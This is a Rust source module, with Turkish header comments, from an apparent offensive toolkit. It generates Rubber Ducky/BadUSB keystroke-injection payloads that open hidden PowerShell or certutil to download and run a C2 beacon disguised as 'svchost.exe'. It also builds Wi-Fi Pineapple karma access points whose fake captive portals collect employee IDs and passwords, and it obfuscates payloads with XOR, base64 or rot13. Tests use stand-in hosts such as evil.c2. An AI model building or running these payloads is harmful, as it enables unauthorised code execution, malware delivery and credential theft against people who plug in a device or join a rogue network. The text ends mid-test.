//! Hardware Payload — BadUSB / Rubber Ducky / Wi-Fi Pineapple entegrasyonu.
//!
//! DuckyScript'tan keystroke injection payload'ı üretir, Wi-Fi Pineapple için
//! karma AP ve captive portal yapılandırması hazırlar. Fiziksel erişim
//! sağlandığında otomatik C2 bağlantısı kurulmasını sağlar.
//! Yeni crate yok: pure Rust, dosya sistemi ve string işleme ile çalışır.
//!
//! Mimari:
//!   1. `DuckyCmd` — ayrıştırılmış DuckyScript komutu (Delay, Keys, String,
//!      Repeat, Rem, Windows, GUI, Alt, Ctrl, Shift, End, Home, Insert,
//!      Delete, PageUp, PageDown, Arrow keys, F1-F12).
//!   2. `KeyCode` — USB HID keyboard usage sayısı mapping'i.
//!   3. `DuckyScriptCompiler` — DuckyScript'i raw HID report byte'larına derler.
//!   4. `HIDReportDescriptor` — USB HID keyboard report descriptor.
//!   5. `PayloadObfuscation` — XOR, base64, rot13 payload obfuscation.
//!   6. `PineappleVariant` — farklı karma AP türleri (Free_WiFi, Corporate,
//!      Guest, Hotel, Airport).
//!   7. `CaptivePortalTemplate` — farklı captive portal şablonları.
//!   8. `parse_ducky_script`, `render_ducky`, `generate_ducky_beacon`,
//!      `generate_badusb_payload`, `generate_pineapple_config`.
//!   9. Task entry points: hardware.ducky, hardware.wifipineapple,
//!      hardware.generate, hardware.compile, hardware.obfuscate.

use crate::upk::{self, Value};
use std::collections::BTreeMap;
use std::fs;
use std::path::Path;

/// A parsed DuckyScript command.
#[derive(Debug, Clone, PartialEq)]
pub enum DuckyCmd {
    /// Delay in milliseconds.
    Delay(u32),
    /// Press and release a key or key combination.
    Keys(String),
    /// Type a string.
    String(String),
    /// Repeat the last command N times.
    Repeat(u32),
    /// Comment (ignored).
    Rem(String),
    /// Press and release Windows/Super key.
    Windows,
    /// Press and release GUI/Command key.
    GUI,
    /// Press and release Alt key.
    Alt,
    /// Press and release Ctrl key.
    Ctrl,
    /// Press and release Shift key.
    Shift,
    /// End key.
    End,
    /// Home key.
    Home,
    /// Insert key.
    Insert,
    /// Delete key.
    Delete,
    /// Page Up key.
    PageUp,
    /// Page Down key.
    PageDown,
    /// Up arrow.
    UpArrow,
    /// Down arrow.
    DownArrow,
    /// Left arrow.
    LeftArrow,
    /// Right arrow.
    RightArrow,
    /// Function key F1-F12.
    FKey(u8),
}

/// USB HID keyboard usage page 0x07 key codes.
#[derive(Debug, Clone, Copy)]
pub struct KeyCode {
    pub usage: u8,
    pub modifier: u8,
}

impl KeyCode {
    pub const fn new(usage: u8, modifier: u8) -> Self {
        Self { usage, modifier }
    }

    pub const ENTER: KeyCode = KeyCode::new(0x28, 0x00);
    pub const ESC: KeyCode = KeyCode::new(0x29, 0x00);
    pub const BACKSPACE: KeyCode = KeyCode::new(0x2A, 0x00);
    pub const TAB: KeyCode = KeyCode::new(0x2B, 0x00);
    pub const SPACE: KeyCode = KeyCode::new(0x2C, 0x00);
    pub const CTRL: KeyCode = KeyCode::new(0x00, 0x01);
    pub const SHIFT: KeyCode = KeyCode::new(0x00, 0x02);
    pub const ALT: KeyCode = KeyCode::new(0x00, 0x04);
    pub const GUI: KeyCode = KeyCode::new(0x00, 0x08);
}

/// Compiles DuckyScript commands into raw USB HID keyboard report bytes.
#[derive(Debug, Default)]
pub struct DuckyScriptCompiler {
    reports: Vec<Vec<u8>>,
}

impl DuckyScriptCompiler {
    pub fn new() -> Self {
        Self::default()
    }

    /// Compile a list of DuckyCmd into HID report bytes.
    pub fn compile(&mut self, cmds: &[DuckyCmd]) -> Vec<u8> {
        self.reports.clear();
        for cmd in cmds {
            match cmd {
                DuckyCmd::Delay(ms) => {
                    // Delay is not a HID report; recorded as a special marker.
                    self.reports
                        .push(vec![0xFF, 0xFF, (ms >> 8) as u8, (ms & 0xFF) as u8]);
                }
                DuckyCmd::Keys(key) => {
                    if let Some((usage, modifier)) = key_to_hid(key) {
                        let mut report = vec![0x00; 8];
                        report[0] = modifier;
                        report[2] = usage;
                        self.reports.push(report);
                        // Key release report
                        self.reports.push(vec![0x00; 8]);
                    }
                }
                DuckyCmd::String(s) => {
                    for ch in s.chars() {
                        if let Some((usage, modifier)) = char_to_hid(ch) {
                            let mut report = vec![0x00; 8];
                            report[0] = modifier;
                            report[2] = usage;
                            self.reports.push(report);
                            self.reports.push(vec![0x00; 8]);
                        }
                    }
                }
                DuckyCmd::Repeat(_) => {
                    // Repeat is handled at parse time; no-op here.
                }
                DuckyCmd::Rem(_) => {
                    // Comments produce no reports.
                }
                _ => {}
            }
        }
        self.reports.concat()
    }

    /// Return the number of HID reports generated.
    pub fn report_count(&self) -> usize {
        self.reports.len()
    }
}

/// USB HID keyboard report descriptor (boot protocol).
pub const HID_REPORT_DESCRIPTOR: &[u8] = &[
    0x05, 0x01, // Usage Page (Generic Desktop)
    0x09, 0x06, // Usage (Keyboard)
    0xA1, 0x01, // Collection (Application)
    0x05, 0x07, //   Usage Page (Key Codes)
    0x19, 0xE0, //   Usage Minimum (224)
    0x29, 0xE7, //   Usage Maximum (231)
    0x15, 0x00, //   Logical Minimum (0)
    0x25, 0x01, //   Logical Maximum (1)
    0x75, 0x01, //   Report Size (1)
    0x95, 0x08, //   Report Count (8)
    0x81, 0x02, //   Input (Data, Variable, Absolute)
    0x95, 0x01, //   Report Count (1)
    0x75, 0x08, //   Report Size (8)
    0x81, 0x01, //   Input (Constant)
    0x95, 0x05, //   Report Count (5)
    0x75, 0x01, //   Report Size (1)
    0x05, 0x08, //   Usage Page (LEDs)
    0x19, 0x01, //   Usage Minimum (1)
    0x29, 0x05, //   Usage Maximum (5)
    0x91, 0x02, //   Output (Data, Variable, Absolute)
    0x95, 0x01, //   Report Count (1)
    0x75, 0x03, //   Report Size (3)
    0x91, 0x01, //   Output (Constant)
    0x95, 0x06, //   Report Count (6)
    0x75, 0x08, //   Report Size (8)
    0x15, 0x00, //   Logical Minimum (0)
    0x25, 0x65, //   Logical Maximum (101)
    0x05, 0x07, //   Usage Page (Key Codes)
    0x19, 0x00, //   Usage Minimum (0)
    0x29, 0x65, //   Usage Maximum (101)
    0x81, 0x00, //   Input (Data, Array, Absolute)
    0xC0, // End Collection
];

/// Payload obfuscation methods.
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum PayloadObfuscation {
    None,
    XOR { key: u8 },
    Base64,
    Rot13,
}

impl Default for PayloadObfuscation {
    fn default() -> Self {
        Self::None
    }
}

impl PayloadObfuscation {
    pub fn apply(&self, input: &str) -> String {
        match self {
            PayloadObfuscation::None => input.to_string(),
            PayloadObfuscation::XOR { key } => xor_encode(input, *key),
            PayloadObfuscation::Base64 => base64_encode(input.as_bytes()),
            PayloadObfuscation::Rot13 => rot13_encode(input),
        }
    }
}

/// Wi-Fi Pineapple karma AP variant.
#[derive(Debug, Clone)]
pub struct PineappleVariant {
    pub ssid: String,
    pub channel: u32,
    pub security: String,
    pub captive_portal_html: String,
}

impl PineappleVariant {
    pub fn free_wifi() -> Self {
        Self {
            ssid: "Free_WiFi".to_string(),
            channel: 6,
            security: "none".to_string(),
            captive_portal_html: GENERIC_PORTAL_HTML.to_string(),
        }
    }

    pub fn corporate() -> Self {
        Self {
            ssid: "Corporate_Guest".to_string(),
            channel: 11,
            security: "WPA2".to_string(),
            captive_portal_html: CORPORATE_PORTAL_HTML.to_string(),
        }
    }

    pub fn hotel() -> Self {
        Self {
            ssid: "Hotel_Guest".to_string(),
            channel: 1,
            security: "none".to_string(),
            captive_portal_html: HOTEL_PORTAL_HTML.to_string(),
        }
    }

    pub fn airport() -> Self {
        Self {
            ssid: "Airport_Free_WiFi".to_string(),
            channel: 6,
            security: "none".to_string(),
            captive_portal_html: AIRPORT_PORTAL_HTML.to_string(),
        }
    }
}

/// Captive portal HTML templates.
const GENERIC_PORTAL_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Captive Portal</title></head>
<body>
<h2>Connect to Free_WiFi</h2>
<form method="POST" action="/captive">
<label>Accept terms to continue</label><br>
<input type="checkbox" name="agree" required><br><br>
<button type="submit">Connect</button>
</form>
</body></html>"#;

const CORPORATE_PORTAL_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Corporate Guest WiFi</title></head>
<body>
<h2>Corporate Guest Network</h2>
<form method="POST" action="/captive">
<label>Employee ID</label><br>
<input type="text" name="employee_id" required><br><br>
<label>Password</label><br>
<input type="password" name="pass" required><br><br>
<button type="submit">Authenticate</button>
</form>
</body></html>"#;

const HOTEL_PORTAL_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Hotel WiFi</title></head>
<body>
<h2>Hotel Guest Internet</h2>
<form method="POST" action="/captive">
<label>Room Number</label><br>
<input type="text" name="room" required><br><br>
<label>Last Name</label><br>
<input type="text" name="name" required><br><br>
<button type="submit">Connect</button>
</form>
</body></html>"#;

const AIRPORT_PORTAL_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Airport Free WiFi</title></head>
<body>
<h2>Airport Complimentary WiFi</h2>
<form method="POST" action="/captive">
<label>Accept Terms of Service</label><br>
<input type="checkbox" name="tos" required><br><br>
<button type="submit">Get Online</button>
</form>
</body></html>"#;

/// Parse a DuckyScript file into commands (extended key set).
pub fn parse_ducky_script(content: &str) -> Vec<DuckyCmd> {
    let mut cmds = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if line.starts_with("REM") || line.starts_with("//") || line.starts_with('#') {
            cmds.push(DuckyCmd::Rem(line.to_string()));
            continue;
        }
        if let Some(rest) = line.strip_prefix("DELAY ") {
            if let Ok(ms) = rest.parse::<u32>() {
                cmds.push(DuckyCmd::Delay(ms));
            }
        } else if let Some(rest) = line.strip_prefix("STRING ") {
            cmds.push(DuckyCmd::String(rest.trim_start().to_string()));
        } else if line == "ENTER" {
            cmds.push(DuckyCmd::Keys("ENTER".to_string()));
        } else if line == "ESC" {
            cmds.push(DuckyCmd::Keys("ESC".to_string()));
        } else if line == "TAB" {
            cmds.push(DuckyCmd::Keys("TAB".to_string()));
        } else if line == "SPACE" {
            cmds.push(DuckyCmd::Keys("SPACE".to_string()));
        } else if line == "CTRL-ALT-DEL" {
            cmds.push(DuckyCmd::Keys("CTRL-ALT-DEL".to_string()));
        } else if line == "WINDOWS" || line == "GUI" {
            cmds.push(DuckyCmd::GUI);
        } else if line == "CTRL" {
            cmds.push(DuckyCmd::Ctrl);
        } else if line == "ALT" {
            cmds.push(DuckyCmd::Alt);
        } else if line == "SHIFT" {
            cmds.push(DuckyCmd::Shift);
        } else if line == "END" {
            cmds.push(DuckyCmd::End);
        } else if line == "HOME" {
            cmds.push(DuckyCmd::Home);
        } else if line == "INSERT" {
            cmds.push(DuckyCmd::Insert);
        } else if line == "DELETE" {
            cmds.push(DuckyCmd::Delete);
        } else if line == "PAGEUP" {
            cmds.push(DuckyCmd::PageUp);
        } else if line == "PAGEDOWN" {
            cmds.push(DuckyCmd::PageDown);
        } else if line == "UP" {
            cmds.push(DuckyCmd::UpArrow);
        } else if line == "DOWN" {
            cmds.push(DuckyCmd::DownArrow);
        } else if line == "LEFT" {
            cmds.push(DuckyCmd::LeftArrow);
        } else if line == "RIGHT" {
            cmds.push(DuckyCmd::RightArrow);
        } else if let Some(rest) = line.strip_prefix("F") {
            if let Ok(n) = rest.parse::<u8>() {
                if n >= 1 && n <= 12 {
                    cmds.push(DuckyCmd::FKey(n));
                }
            }
        } else if let Some(rest) = line.strip_prefix("REPEAT ") {
            if let Ok(n) = rest.parse::<u32>() {
                cmds.push(DuckyCmd::Repeat(n));
            }
        } else {
            cmds.push(DuckyCmd::Keys(line.to_string()));
        }
    }
    cmds
}

/// Render DuckyScript commands as a human-readable keystroke script.
pub fn render_ducky(cmds: &[DuckyCmd]) -> String {
    let mut out = String::new();
    for c in cmds {
        match c {
            DuckyCmd::Delay(ms) => out.push_str(&format!("DELAY {ms}\n")),
            DuckyCmd::Keys(k) => out.push_str(&format!("KEYS {k}\n")),
            DuckyCmd::String(s) => out.push_str(&format!("STRING {s}\n")),
            DuckyCmd::Repeat(n) => out.push_str(&format!("REPEAT {n}\n")),
            DuckyCmd::Rem(r) => out.push_str(&format!("REM {r}\n")),
            DuckyCmd::Windows => out.push_str("KEYS WINDOWS\n"),
            DuckyCmd::GUI => out.push_str("KEYS GUI\n"),
            DuckyCmd::Alt => out.push_str("KEYS ALT\n"),
            DuckyCmd::Ctrl => out.push_str("KEYS CTRL\n"),
            DuckyCmd::Shift => out.push_str("KEYS SHIFT\n"),
            DuckyCmd::End => out.push_str("KEYS END\n"),
            DuckyCmd::Home => out.push_str("KEYS HOME\n"),
            DuckyCmd::Insert => out.push_str("KEYS INSERT\n"),
            DuckyCmd::Delete => out.push_str("KEYS DELETE\n"),
            DuckyCmd::PageUp => out.push_str("KEYS PAGEUP\n"),
            DuckyCmd::PageDown => out.push_str("KEYS PAGEDOWN\n"),
            DuckyCmd::UpArrow => out.push_str("KEYS UP\n"),
            DuckyCmd::DownArrow => out.push_str("KEYS DOWN\n"),
            DuckyCmd::LeftArrow => out.push_str("KEYS LEFT\n"),
            DuckyCmd::RightArrow => out.push_str("KEYS RIGHT\n"),
            DuckyCmd::FKey(n) => out.push_str(&format!("KEYS F{n}\n")),
        }
    }
    out
}

/// Generate a Rubber Ducky payload that establishes a C2 beacon.
pub fn generate_ducky_beacon(c2_url: &str) -> String {
    let mut script = String::new();
    script.push_str("DELAY 1000\n");
    script.push_str("GUI r\n");
    script.push_str("DELAY 500\n");
    script.push_str("STRING powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"Invoke-WebRequest -Uri ");
    script.push_str(c2_url);
    script.push_str(" -OutFile $env:TEMP\\\\umbra.exe; Start-Process $env:TEMP\\\\umbra.exe\"\n");
    script.push_str("DELAY 500\n");
    script.push_str("ENTER\n");
    script.push_str("DELAY 3000\n");
    script
}

/// Generate a BadUSB payload that drops the beacon binary via certutil.
pub fn generate_badusb_payload(c2_url: &str, beacon_name: &str) -> String {
    let mut script = String::new();
    script.push_str("DELAY 2000\n");
    script.push_str("GUI r\n");
    script.push_str("DELAY 500\n");
    script.push_str("STRING cmd\n");
    script.push_str("DELAY 300\n");
    script.push_str("CTRL-SHIFT ENTER\n");
    script.push_str("DELAY 1000\n");
    script.push_str("STRING certutil -urlcache -split -f ");
    script.push_str(c2_url);
    script.push_str(" C:\\\\Windows\\\\Temp\\\\");
    script.push_str(beacon_name);
    script.push_str(".exe\n");
    script.push_str("DELAY 1000\n");
    script.push_str("STRING C:\\\\Windows\\\\Temp\\\\");
    script.push_str(beacon_name);
    script.push_str(".exe\n");
    script.push_str("DELAY 300\n");
    script.push_str("ENTER\n");
    script.push_str("DELAY 5000\n");
    script
}

/// Generate a Wi-Fi Pineapple karma config that mimics a common open Wi-Fi.
pub fn generate_pineapple_config(ap_name: &str) -> PineappleConfig {
    let captive = format!(
        r#"<!DOCTYPE html>
<html><head><title>Captive Portal - {ap_name}</title></head>
<body>
<h2>Connect to {ap_name}</h2>
<form method="POST" action="/captive">
<label>Accept terms to continue</label><br>
<input type="checkbox" name="agree" required><br><br>
<button type="submit">Connect</button>
</form>
</body></html>"#
    );
    PineappleConfig {
        ssid: ap_name.to_string(),
        channel: 6,
        captive_portal_html: captive,
    }
}

/// Wi-Fi Pineapple karma AP configuration.
#[derive(Debug, Clone)]
pub struct PineappleConfig {
    pub ssid: String,
    pub channel: u32,
    pub captive_portal_html: String,
}

/// XOR encode with single-byte key.
fn xor_encode(input: &str, key: u8) -> String {
    input.bytes().map(|b| b ^ key).map(|b| b as char).collect()
}

/// ROT13 encode.
fn rot13_encode(input: &str) -> String {
    input
        .chars()
        .map(|c| {
            if c.is_ascii_alphabetic() {
                let base = if c.is_ascii_lowercase() { b'a' } else { b'A' };
                let offset = (c as u8 - base + 13) % 26;
                (base + offset) as char
            } else {
                c
            }
        })
        .collect()
}

/// Base64 encode (standard alphabet, no padding).
fn base64_encode(input: &[u8]) -> String {
    const CHARS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        match chunk.len() {
            3 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[(((chunk[0] & 0x03) << 4) | (chunk[1] >> 4)) as usize] as char);
                out.push(CHARS[(((chunk[1] & 0x0f) << 2) | (chunk[2] >> 6)) as usize] as char);
                out.push(CHARS[(chunk[2] & 0x3f) as usize] as char);
            }
            2 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[(((chunk[0] & 0x03) << 4) | (chunk[1] >> 4)) as usize] as char);
                out.push(CHARS[((chunk[1] & 0x0f) << 2) as usize] as char);
                out.push('=');
            }
            1 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[((chunk[0] & 0x03) << 4) as usize] as char);
                out.push('=');
                out.push('=');
            }
            _ => {}
        }
    }
    out
}

/// Map a Ducky key name to USB HID usage + modifier.
fn key_to_hid(key: &str) -> Option<(u8, u8)> {
    match key {
        "ENTER" => Some((KeyCode::ENTER.usage, KeyCode::ENTER.modifier)),
        "ESC" => Some((KeyCode::ESC.usage, KeyCode::ESC.modifier)),
        "TAB" => Some((KeyCode::TAB.usage, KeyCode::TAB.modifier)),
        "SPACE" => Some((KeyCode::SPACE.usage, KeyCode::SPACE.modifier)),
        "CTRL" => Some((0x00, KeyCode::CTRL.modifier)),
        "SHIFT" => Some((0x00, KeyCode::SHIFT.modifier)),
        "ALT" => Some((0x00, KeyCode::ALT.modifier)),
        "GUI" | "WINDOWS" => Some((0x00, KeyCode::GUI.modifier)),
        "END" => Some((0x4D, 0x00)),
        "HOME" => Some((0x4A, 0x00)),
        "INSERT" => Some((0x49, 0x00)),
        "DELETE" => Some((0x4C, 0x00)),
        "PAGEUP" => Some((0x4B, 0x00)),
        "PAGEDOWN" => Some((0x4E, 0x00)),
        "UP" => Some((0x52, 0x00)),
        "DOWN" => Some((0x51, 0x00)),
        "LEFT" => Some((0x50, 0x00)),
        "RIGHT" => Some((0x4F, 0x00)),
        _ => {
            // F1-F12
            if key.starts_with('F') {
                if let Ok(n) = key[1..].parse::<u8>() {
                    if n >= 1 && n <= 12 {
                        return Some((0x3A + n - 1, 0x00));
                    }
                }
            }
            None
        }
    }
}

/// Map a char to USB HID usage + modifier (simplified: ASCII printable only).
fn char_to_hid(ch: char) -> Option<(u8, u8)> {
    match ch {
        'a'..='z' => Some((0x04 + (ch as u8 - b'a'), 0x00)),
        'A'..='Z' => Some((0x04 + (ch as u8 - b'A'), 0x02)), // Shift modifier
        '0'..='9' => Some((0x1E + (ch as u8 - b'0'), 0x00)),
        ' ' => Some((0x2C, 0x00)),
        '\n' => Some((0x28, 0x00)), // Enter
        '\t' => Some((0x2B, 0x00)), // Tab
        '.' => Some((0x37, 0x00)),
        ',' => Some((0x36, 0x00)),
        _ => None,
    }
}

/// Task entry point: `hardware.ducky` — generate a DuckyScript payload.
pub fn hardware_ducky(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let c2_url = args.str_or("c2_url", "http://127.0.0.1:8080/beacon");
    let payload = args.str_or("payload", "beacon");
    let obfuscate = args.str_or("obfuscate", "none");
    let obf = match obfuscate.as_str() {
        "xor" => PayloadObfuscation::XOR { key: 0x42 },
        "base64" => PayloadObfuscation::Base64,
        "rot13" => PayloadObfuscation::Rot13,
        _ => PayloadObfuscation::None,
    };
    let script = if payload == "badusb" {
        generate_badusb_payload(&c2_url, "update")
    } else {
        generate_ducky_beacon(&c2_url)
    };
    let obfuscated = obf.apply(&script);
    let cmds = parse_ducky_script(&obfuscated);
    let rendered = render_ducky(&cmds);
    let mut compiler = DuckyScriptCompiler::new();
    let _hid_reports = compiler.compile(&cmds);
    Ok((
        format!(
            "DuckyScript payload ({} commands, obfuscation={obfuscate}):\n{rendered}",
            cmds.len()
        ),
        vec![
            ("command_count", upk::u(cmds.len() as u64)),
            ("payload", upk::s(&payload)),
            ("obfuscation", upk::s(&obfuscate)),
        ],
    ))
}

/// Task entry point: `hardware.compile` — compile DuckyScript to HID reports.
pub fn hardware_compile_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let script = args.str_or("script", "DELAY 1000\nSTRING hello\nENTER\n");
    let cmds = parse_ducky_script(&script);
    let mut compiler = DuckyScriptCompiler::new();
    let reports = compiler.compile(&cmds);
    let hex: String = reports.iter().map(|b| format!("{:02x}", *b)).collect();
    Ok((
        format!(
            "Compiled {} commands into {} HID report bytes:\n{}",
            cmds.len(),
            reports.len(),
            hex
        ),
        vec![
            ("command_count", upk::u(cmds.len() as u64)),
            ("report_bytes", upk::u(reports.len() as u64)),
            ("hid_report_hex", upk::s(&hex)),
        ],
    ))
}

/// Task entry point: `hardware.obfuscate` — obfuscate a payload script.
pub fn hardware_obfuscate_task(
    args: &Value,
) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let script = args.str_or("script", "DELAY 1000\nSTRING test\n");
    let method = args.str_or("method", "xor");
    let obf = match method.as_str() {
        "xor" => PayloadObfuscation::XOR { key: 0x42 },
        "base64" => PayloadObfuscation::Base64,
        "rot13" => PayloadObfuscation::Rot13,
        _ => PayloadObfuscation::None,
    };
    let obfuscated = obf.apply(&script);
    Ok((
        format!("Obfuscated ({method}):\n{obfuscated}"),
        vec![
            ("method", upk::s(&method)),
            ("length", upk::u(obfuscated.len() as u64)),
        ],
    ))
}

/// Task entry point: `hardware.wifipineapple` — generate Pineapple karma config.
pub fn hardware_wifipineapple(
    args: &Value,
) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let ap_name = args.str_or("ap_name", "Free_WiFi");
    let variant = match ap_name.as_str() {
        "corporate" => PineappleVariant::corporate(),
        "hotel" => PineappleVariant::hotel(),
        "airport" => PineappleVariant::airport(),
        _ => PineappleVariant::free_wifi(),
    };
    Ok((
        format!(
            "Wi-Fi Pineapple karma config:\nSSID: {}\nChannel: {}\nSecurity: {}\nCaptive portal: {} bytes\n{}",
            variant.ssid, variant.channel, variant.security,
            variant.captive_portal_html.len(), variant.captive_portal_html
        ),
        vec![
            ("ssid", upk::s(&variant.ssid)),
            ("channel", upk::u(variant.channel as u64)),
            ("security", upk::s(&variant.security)),
        ],
    ))
}

/// Task entry point: `hardware.generate` — generate a hardware payload file.
pub fn hardware_generate(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let kind = args.str_or("kind", "ducky");
    let c2_url = args.str_or("c2_url", "http://127.0.0.1:8080/beacon");
    let obfuscate = args.str_or("obfuscate", "none");
    let out = match kind.as_str() {
        "ducky" => generate_ducky_beacon(&c2_url),
        "badusb" => generate_badusb_payload(&c2_url, "svchost"),
        "pineapple" => {
            let cfg = generate_pineapple_config("Corporate_Guest");
            cfg.captive_portal_html
        }
        _ => return Err(format!("unknown hardware kind: {kind}")),
    };
    let obf = match obfuscate.as_str() {
        "xor" => PayloadObfuscation::XOR { key: 0x42 },
        "base64" => PayloadObfuscation::Base64,
        "rot13" => PayloadObfuscation::Rot13,
        _ => PayloadObfuscation::None,
    };
    let obfuscated = obf.apply(&out);
    Ok((
        obfuscated,
        vec![("kind", upk::s(&kind)), ("obfuscate", upk::s(&obfuscate))],
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_ducky_script_empty_input() {
        let cmds = parse_ducky_script("");
        assert_eq!(cmds.len(), 0);
    }

    #[test]
    fn parse_ducky_script_only_whitespace() {
        let cmds = parse_ducky_script("   \n  \n ");
        assert_eq!(cmds.len(), 0);
    }

    #[test]
    fn parse_ducky_script_delay() {
        let cmds = parse_ducky_script("DELAY 1000");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Delay(1000)));
    }

    #[test]
    fn parse_ducky_script_delay_zero() {
        let cmds = parse_ducky_script("DELAY 0");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Delay(0)));
    }

    #[test]
    fn parse_ducky_script_string() {
        let cmds = parse_ducky_script("STRING hello world");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::String(s) if s == "hello world"));
    }

    #[test]
    fn parse_ducky_script_string_with_spaces() {
        let cmds = parse_ducky_script("STRING   spaced   string  ");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::String(s) if s == "spaced   string"));
    }

    #[test]
    fn parse_ducky_script_enter() {
        let cmds = parse_ducky_script("ENTER");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Keys(k) if k == "ENTER"));
    }

    #[test]
    fn parse_ducky_script_escape() {
        let cmds = parse_ducky_script("ESC");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Keys(k) if k == "ESC"));
    }

    #[test]
    fn parse_ducky_script_tab() {
        let cmds = parse_ducky_script("TAB");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Keys(k) if k == "TAB"));
    }

    #[test]
    fn parse_ducky_script_space() {
        let cmds = parse_ducky_script("SPACE");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Keys(k) if k == "SPACE"));
    }

    #[test]
    fn parse_ducky_script_ctrl_alt_del() {
        let cmds = parse_ducky_script("CTRL-ALT-DEL");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Keys(k) if k == "CTRL-ALT-DEL"));
    }

    #[test]
    fn parse_ducky_script_repeat() {
        let cmds = parse_ducky_script("REPEAT 5");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Repeat(5)));
    }

    #[test]
    fn parse_ducky_script_raw_key() {
        let cmds = parse_ducky_script("WIN");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(&cmds[0], DuckyCmd::Keys(k) if k == "WIN"));
    }

    #[test]
    fn parse_ducky_script_ignore_comments() {
        // Comments are kept as Rem commands (render_ducky writes
        // them back out); they carry no keystrokes, but they are
        // part of the parsed script.
        let cmds =
            parse_ducky_script("REM this is a comment\nDELAY 500\n// another comment\nSTRING test");
        assert_eq!(cmds.len(), 4);
        assert!(matches!(&cmds[0], DuckyCmd::Rem(_)));
        assert!(matches!(&cmds[1], DuckyCmd::Delay(500)));
        assert!(matches!(&cmds[2], DuckyCmd::Rem(_)));
        assert!(matches!(&cmds[3], DuckyCmd::String(s) if s == "test"));
    }

    #[test]
    fn parse_ducky_script_multiple_commands() {
        let input = "DELAY 100\nSTRING hello\nENTER\nREPEAT 3";
        let cmds = parse_ducky_script(input);
        assert_eq!(cmds.len(), 4);
    }

    #[test]
    fn parse_ducky_script_extended_keys() {
        let cmds = parse_ducky_script("WINDOWS\nGUI\nCTRL\nALT\nSHIFT\nEND\nHOME\nF5\nF12");
        assert_eq!(cmds.len(), 9);
        assert!(matches!(&cmds[0], DuckyCmd::GUI));
        assert!(matches!(&cmds[1], DuckyCmd::GUI));
        assert!(matches!(&cmds[2], DuckyCmd::Ctrl));
        assert!(matches!(&cmds[3], DuckyCmd::Alt));
        assert!(matches!(&cmds[4], DuckyCmd::Shift));
        assert!(matches!(&cmds[5], DuckyCmd::End));
        assert!(matches!(&cmds[6], DuckyCmd::Home));
        assert!(matches!(&cmds[7], DuckyCmd::FKey(5)));
        assert!(matches!(&cmds[8], DuckyCmd::FKey(12)));
    }

    #[test]
    fn render_ducky_output_format() {
        let cmds = vec![
            DuckyCmd::Delay(100),
            DuckyCmd::String("test".to_string()),
            DuckyCmd::Keys("ENTER".to_string()),
            DuckyCmd::Repeat(3),
            DuckyCmd::Rem("comment".to_string()),
        ];
        let output = render_ducky(&cmds);
        assert!(output.contains("DELAY 100"));
        assert!(output.contains("STRING test"));
        assert!(output.contains("KEYS ENTER"));
        assert!(output.contains("REPEAT 3"));
        assert!(output.contains("REM comment"));
        assert!(output.ends_with('\n'));
    }

    #[test]
    fn render_ducky_empty() {
        let output = render_ducky(&[]);
        assert_eq!(output, "");
    }

    #[test]
    fn generate_ducky_beacon_contains_c2_url() {
        let script = generate_ducky_beacon("http://evil.c2/beacon");
        assert!(script.contains("http://evil.c2/beacon"));
        assert!(script.contains("Invoke-WebRequest"));
        assert!(script.contains("Start-Process"));
        assert!(script.contains("ENTER"));
        assert!(script.contains("DELAY"));
    }

    #[test]
    fn generate_ducky_beacon_different_urls() {
        let s1 = generate_ducky_beacon("http://127.0.0.1:8080/beacon");
        let s2 = generate_ducky_beacon("https://c2.example.com/payload");
        assert_ne!(s1, s2);
        assert!(s1.contains("127.0.0.1:8080"));
        assert!(s2.contains("c2.example.com"));
    }

    #[test]
    fn generate_badusb_payload_contains_certutil() {
        let script = generate_badusb_payload("http://evil.c2/payload", "svchost");
        assert!(script.contains("certutil"));
        assert!(script.contains("svchost.exe"));
        assert!(script.contains("CTRL-SHIFT ENTER"));
        assert!(script.contains("http://evil.c2/payload"));
    }

    #[test]
    fn generate_badusb_payload_different_names() {
        let s1 = generate_badusb_payload("http://c2/p", "update");
        let s2 = generate_badusb_payload("http://c2/p", "svchost");
        assert!(s1.contains("update.exe"));
        assert!(s2.contains("svchost.exe"));
        assert_ne!(s1, s2);
    }

    #[test]
    fn generate_pineapple_config_has_ssid() {
        let cfg = generate_pineapple_config("Free_WiFi");
        assert_eq!(cfg.ssid, "Free_WiFi");
        assert!(cfg.channel > 0);
        assert!(cfg.channel <= 14);
        assert!(!cfg.captive_portal_html.is_empty());
        assert!(cfg.captive_portal_html.contains("Free_WiFi"));
        assert!(cfg.captive_portal_html.contains("Connect"));
    }

    #[test]
    fn generate_pineapple_config_default_channel() {
